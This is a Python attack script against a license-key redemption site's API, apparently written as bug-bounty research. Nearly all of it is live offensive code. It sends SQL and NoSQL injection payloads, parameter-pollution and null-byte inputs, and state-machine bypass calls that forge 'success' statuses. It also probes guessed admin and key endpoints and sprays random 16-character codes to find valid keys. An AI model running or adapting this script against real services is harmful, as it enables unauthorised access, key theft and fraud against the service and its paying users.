#!/usr/bin/env python3
"""
Aigun CDK State Machine Bypass & Key Prediction
Based on reverse-engineered client JS flow:

  FLOW:
  1. POST /api/redeem  {code: 16_CHAR}  -> status: legacy|valid|queued
  2. POST /api/json    {code: X, payload: CHATGPT_SESSION_JSON}  -> queue_position, queue_status
  3. POST /api/status   {code: X}  -> poll queue: waiting|finalizing|success
  4. POST /api/activate {code: X}  -> called via keepalive after success, invalidates code

  KEY INSIGHTS FROM JS:
  - Code is normalized: stripped spaces/dashes, uppercase, must be 16 chars
  - Content-Type is x-www-form-urlencoded (NOT JSON!)
  - /api/json accepts ANY non-empty payload text (placeholder says "Paste any non-empty payload text here")
  - /api/activate is called with keepalive flag after queue reaches 'success'
  - Batch mode: up to 20 codes at once
  - Queue position defaults to 2023
  - json_prefix defaults to '{"WARNING_BANNER":"!!!!!!!!!!!!!!!!!!!!'

  ATTACK VECTORS:
  A) Skip CDK validation - call /api/json directly without /api/redeem
  B) Skip JSON payload - call /api/status directly
  C) Replay/force queue status to 'success'
  D) Call /api/activate directly to get activation data
  E) CDK format brute-force (16 uppercase alphanum)
  F) Test if /api/json validates the payload content
  G) Test if activationCode in dataset can be manipulated
  H) Content-Type mismatch (JS uses form-urlencoded, we were using JSON!)
"""
import requests, json, time, os, urllib3, string, random, itertools
urllib3.disable_warnings()

OUTPUT_DIR = os.path.join(os.path.dirname(__file__), "aigun-inject-results")
os.makedirs(OUTPUT_DIR, exist_ok=True)

DELAY = 2.0

s = requests.Session()
s.headers.update({
    "X-Intigriti-Research": "Shadowdown",
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
    "Accept": "*/*",
    "Accept-Language": "en-US,en;q=0.9",
    "Origin": "https://key.aigun.online",
    "Referer": "https://key.aigun.online/",
})
s.verify = False

# Get session cookies
print("[*] Getting session from key.aigun.online...")
r = s.get("https://key.aigun.online/", timeout=15)
print(f"    Status: {r.status_code} | Cookies: {dict(s.cookies)}")
time.sleep(DELAY)

results = []
def probe(name, url, data=None, content_type="form", json_body=None):
    """Fire probe. Uses form-urlencoded by default (matching real client)."""
    time.sleep(DELAY)
    t0 = time.time()
    try:
        headers = {}
        if content_type == "form":
            headers["Content-Type"] = "application/x-www-form-urlencoded"
            r = s.post(url, data=data, headers=headers, timeout=12)
        elif content_type == "json":
            headers["Content-Type"] = "application/json"
            r = s.post(url, json=json_body, headers=headers, timeout=12)
        else:
            r = s.post(url, data=data, headers=headers, timeout=12)
        
        elapsed = time.time() - t0
        result = {
            "name": name, "status": r.status_code,
            "time_ms": round(elapsed * 1000), "len": len(r.text),
            "body": r.text[:2000],
        }
        results.append(result)
        
        # Highlight non-standard responses
        marker = ""
        if r.status_code != 404 or len(r.text) != 42:
            marker = " <<"
        if '"valid"' in r.text or '"queued"' in r.text or '"success"' in r.text:
            marker = " [!!!!!!]"
        if '"legacy"' in r.text:
            marker = " [LEGACY]"
        
        print(f"  [{r.status_code}] {elapsed*1000:>6.0f}ms {len(r.text):>5}b  {name}{marker}")
        print(f"       {r.text[:400]}")
        return result
    except Exception as e:
        elapsed = time.time() - t0
        print(f"  [ERR] {elapsed*1000:>6.0f}ms       {name}: {e}")
        return None

# ═══════════════════════════════════════════════════════════════════════
# CRITICAL FIX: Use form-urlencoded (matching real client behavior)
# Previous probes used application/json — server might handle differently!
# ═══════════════════════════════════════════════════════════════════════
print("\n" + "="*70)
print("TEST 1: form-urlencoded vs JSON Content-Type")
print("The REAL client uses x-www-form-urlencoded, NOT JSON!")
print("="*70)

# Form-urlencoded (correct client behavior)
probe("redeem FORM clean", "https://key.aigun.online/api/redeem",
      data={"code": "AAAA1111BBBB2222"})

# JSON (what we've been sending)
probe("redeem JSON clean", "https://key.aigun.online/api/redeem",
      content_type="json", json_body={"code": "AAAA1111BBBB2222"})

# Form-urlencoded with SQLi
probe("redeem FORM sqli", "https://key.aigun.online/api/redeem",
      data={"code": "' OR '1'='1' --"})

# Form with 16-char SQLi-embedded
probe("redeem FORM 16sq1", "https://key.aigun.online/api/redeem",
      data={"code": "' OR '1'='1'  --"})  # padded to 16
probe("redeem FORM 16sq2", "https://key.aigun.online/api/redeem",
      data={"code": "NULL'OR'1'='1'--"})
probe("redeem FORM 16sq3", "https://key.aigun.online/api/redeem",
      data={"code": "AAAA'BBBCCCDDDD"})

# ═══════════════════════════════════════════════════════════════════════
# TEST 2: STATE MACHINE BYPASS — Call endpoints out of order
# ═══════════════════════════════════════════════════════════════════════
print("\n" + "="*70)
print("TEST 2: State Machine Bypass — Out-of-Order Calls")
print("="*70)

# Can we skip /api/redeem and go straight to /api/json?
probe("json SKIP REDEEM empty", "https://key.aigun.online/api/json",
      data={"code": "AAAA1111BBBB2222", "payload": "test"})
probe("json SKIP REDEEM session", "https://key.aigun.online/api/json",
      data={"code": "AAAA1111BBBB2222", "payload": '{"accessToken":"fake","user":{"id":"test"}}'})

# Can we skip to /api/status directly?
probe("status SKIP ALL", "https://key.aigun.online/api/status",
      data={"code": "AAAA1111BBBB2222"})

# Can we skip to /api/activate directly?
probe("activate SKIP ALL", "https://key.aigun.online/api/activate",
      data={"code": "AAAA1111BBBB2222"})

# ═══════════════════════════════════════════════════════════════════════
# TEST 3: FORCE SUCCESS STATE
# ═══════════════════════════════════════════════════════════════════════
print("\n" + "="*70)
print("TEST 3: Force Success State")
print("="*70)

# Send status=success in the request body
probe("status FORCE SUCCESS", "https://key.aigun.online/api/status",
      data={"code": "AAAA1111BBBB2222", "status": "success"})
probe("status FORCE VALID", "https://key.aigun.online/api/status",
      data={"code": "AAAA1111BBBB2222", "status": "valid"})

# Send queue_position=0 
probe("status FORCE POS0", "https://key.aigun.online/api/status",
      data={"code": "AAAA1111BBBB2222", "queue_position": "0"})
probe("status FORCE POS1", "https://key.aigun.online/api/status",
      data={"code": "AAAA1111BBBB2222", "queue_position": "1", "queue_status": "success"})

# JSON body with status override
probe("json FORCE STATUS", "https://key.aigun.online/api/json",
      data={"code": "AAAA1111BBBB2222", "payload": "test", "status": "success", "queue_status": "success"})

# Activate with extra params
probe("activate FORCE", "https://key.aigun.online/api/activate",
      data={"code": "AAAA1111BBBB2222", "status": "success", "activated": "true"})

# ═══════════════════════════════════════════════════════════════════════
# TEST 4: CDK FORMAT TESTING — What format passes server validation?
# ═══════════════════════════════════════════════════════════════════════
print("\n" + "="*70)
print("TEST 4: CDK Format Discovery")
print("="*70)

# The placeholder says "CDK-XXXXXXXXXXXX or 16-character code"
# Client normalizes: strip spaces/dashes, uppercase, check len==16
# Test different 16-char patterns to see if server gives different responses

formats = [
    "0000000000000000",  # all zeros
    "1111111111111111",  # all ones
    "AAAAAAAAAAAAAAAA",  # all A
    "ABCDEFGHIJKLMNOP",  # sequential
    "1234567890123456",  # numeric
    "ABCD1234EFGH5678",  # mixed
    "TEST000000000001",  # incremental
    "TEST000000000002",
    "CDKX000000000001",  # CDK prefix
    "CDKX000000000002",
    "AIGUNKEY00000001",  # brand prefix
    "CHATGPTPRO000001",  # product prefix
    "FFFFFFFFFFFFFFFF",  # all F (hex max)
    "DEADBEEFDEADBEEF",  # hex pattern
    "0A1B2C3D4E5F6789",  # hex chars
]

for fmt in formats:
    probe(f"fmt [{fmt}]", "https://key.aigun.online/api/redeem",
          data={"code": fmt})

# ═══════════════════════════════════════════════════════════════════════
# TEST 5: INJECTION VIA form-urlencoded (different behavior possible!)
# ═══════════════════════════════════════════════════════════════════════
print("\n" + "="*70)
print("TEST 5: Form-Encoded Injection (might bypass JSON sanitization)")
print("="*70)

# Parameter pollution — duplicate code param
probe("redeem DUPL code", "https://key.aigun.online/api/redeem",
      data="code=AAAA1111BBBB2222&code=' OR 1=1--")

# Array notation
probe("redeem ARRAY code[]", "https://key.aigun.online/api/redeem",
      data="code[]=AAAA1111BBBB2222&code[]=' OR 1=1--")

# Nested object notation
probe("redeem OBJ code[$ne]", "https://key.aigun.online/api/redeem",
      data="code[$ne]=")
probe("redeem OBJ code[$gt]", "https://key.aigun.online/api/redeem",
      data="code[$gt]=")
probe("redeem OBJ code[$regex]", "https://key.aigun.online/api/redeem",
      data="code[$regex]=.*")
probe("redeem OBJ code[$exists]", "https://key.aigun.online/api/redeem",
      data="code[$exists]=true")

# NULL bytes
probe("redeem NULL byte", "https://key.aigun.online/api/redeem",
      data={"code": "AAAA1111BBBB2222\x00' OR 1=1--"})

# Newline injection
probe("redeem NEWLINE", "https://key.aigun.online/api/redeem",
      data={"code": "AAAA1111BBBB2222\n' OR 1=1--"})

# ═══════════════════════════════════════════════════════════════════════
# TEST 6: LOOKUP ENDPOINT — Might leak activated code data
# The page has a "Forgot your activation?" section
# ═══════════════════════════════════════════════════════════════════════
print("\n" + "="*70)
print("TEST 6: Lookup Endpoint (Forgot Activation)")
print("="*70)

# The lookup form uses the same /api/redeem endpoint but with the lookup input
# If an activated code is looked up, server might return credentials
probe("lookup FORM", "https://key.aigun.online/api/redeem",
      data={"lookup": "AAAA1111BBBB2222"})
probe("lookup CODE+LOOKUP", "https://key.aigun.online/api/redeem",
      data={"code": "AAAA1111BBBB2222", "lookup": "AAAA1111BBBB2222"})

# Maybe there's a separate lookup endpoint
probe("GET lookup", "https://key.aigun.online/api/lookup",
      data={"code": "AAAA1111BBBB2222"})
probe("GET check", "https://key.aigun.online/api/check",
      data={"code": "AAAA1111BBBB2222"})
probe("GET verify", "https://key.aigun.online/api/verify",
      data={"code": "AAAA1111BBBB2222"})
probe("GET validate", "https://key.aigun.online/api/validate",
      data={"code": "AAAA1111BBBB2222"})
probe("GET info", "https://key.aigun.online/api/info",
      data={"code": "AAAA1111BBBB2222"})
probe("GET keys", "https://key.aigun.online/api/keys",
      data={})
probe("GET admin", "https://key.aigun.online/api/admin",
      data={})
probe("GET codes", "https://key.aigun.online/api/codes",
      data={})

# ═══════════════════════════════════════════════════════════════════════
# TEST 7: RANDOM 16-CHAR CODE SPRAY — Looking for valid/legacy hits
# ═══════════════════════════════════════════════════════════════════════
print("\n" + "="*70)
print("TEST 7: Random CDK Spray (50 codes)")
print("="*70)

charset = string.ascii_uppercase + string.digits
for i in range(50):
    code = ''.join(random.choices(charset, k=16))
    time.sleep(0.8)  # Faster for spray
    t0 = time.time()
    try:
        r = s.post("https://key.aigun.online/api/redeem",
                   data={"code": code},
                   headers={"Content-Type": "application/x-www-form-urlencoded"},
                   timeout=10)
        elapsed = time.time() - t0
        
        body = r.text
        marker = ""
        if '"valid"' in body or '"queued"' in body or '"success"' in body or '"legacy"' in body:
            marker = f" [!!! {body[:200]}]"
            print(f"  [!!!!!] {code} => {r.status_code} {len(body)}b {body[:300]}")
        
        if (i + 1) % 10 == 0:
            print(f"  [{i+1}/50] last: {code} => {r.status_code} {len(body)}b{marker}")
        
        results.append({
            "name": f"spray_{code}", "status": r.status_code,
            "time_ms": round((time.time()-t0)*1000), "len": len(body),
            "body": body[:500],
        })
    except Exception as e:
        print(f"  [ERR] {code}: {e}")

# ═══════════════════════════════════════════════════════════════════════
# SAVE
# ═══════════════════════════════════════════════════════════════════════
ts = time.strftime("%Y%m%d_%H%M%S")
with open(os.path.join(OUTPUT_DIR, f"cdk_bypass_{ts}.json"), "w", encoding="utf-8") as f:
    json.dump(results, f, indent=2, ensure_ascii=False)

# Summary
print("\n" + "="*70)
print("SUMMARY")
print("="*70)

# Find non-standard responses
interesting = [r for r in results if r["len"] != 42 or r["status"] != 404]
print(f"\nTotal probes: {len(results)}")
print(f"Non-standard responses: {len(interesting)}")
for r in interesting:
    print(f"  [{r['status']}] {r['len']:>5}b {r['time_ms']:>5}ms  {r['name']}")
    print(f"       {r['body'][:300]}")

# Any hits?
hits = [r for r in results if any(kw in r.get("body","") for kw in ['"valid"', '"queued"', '"success"', '"legacy"', 'token', 'password', 'credential'])]
if hits:
    print(f"\n[!!!] CRITICAL HITS FOUND: {len(hits)}")
    for h in hits:
        print(f"  {h['name']}: {h['body'][:500]}")
else:
    print("\nNo valid CDK hits in spray.")

print(f"\nSaved: aigun-inject-results/cdk_bypass_{ts}.json")
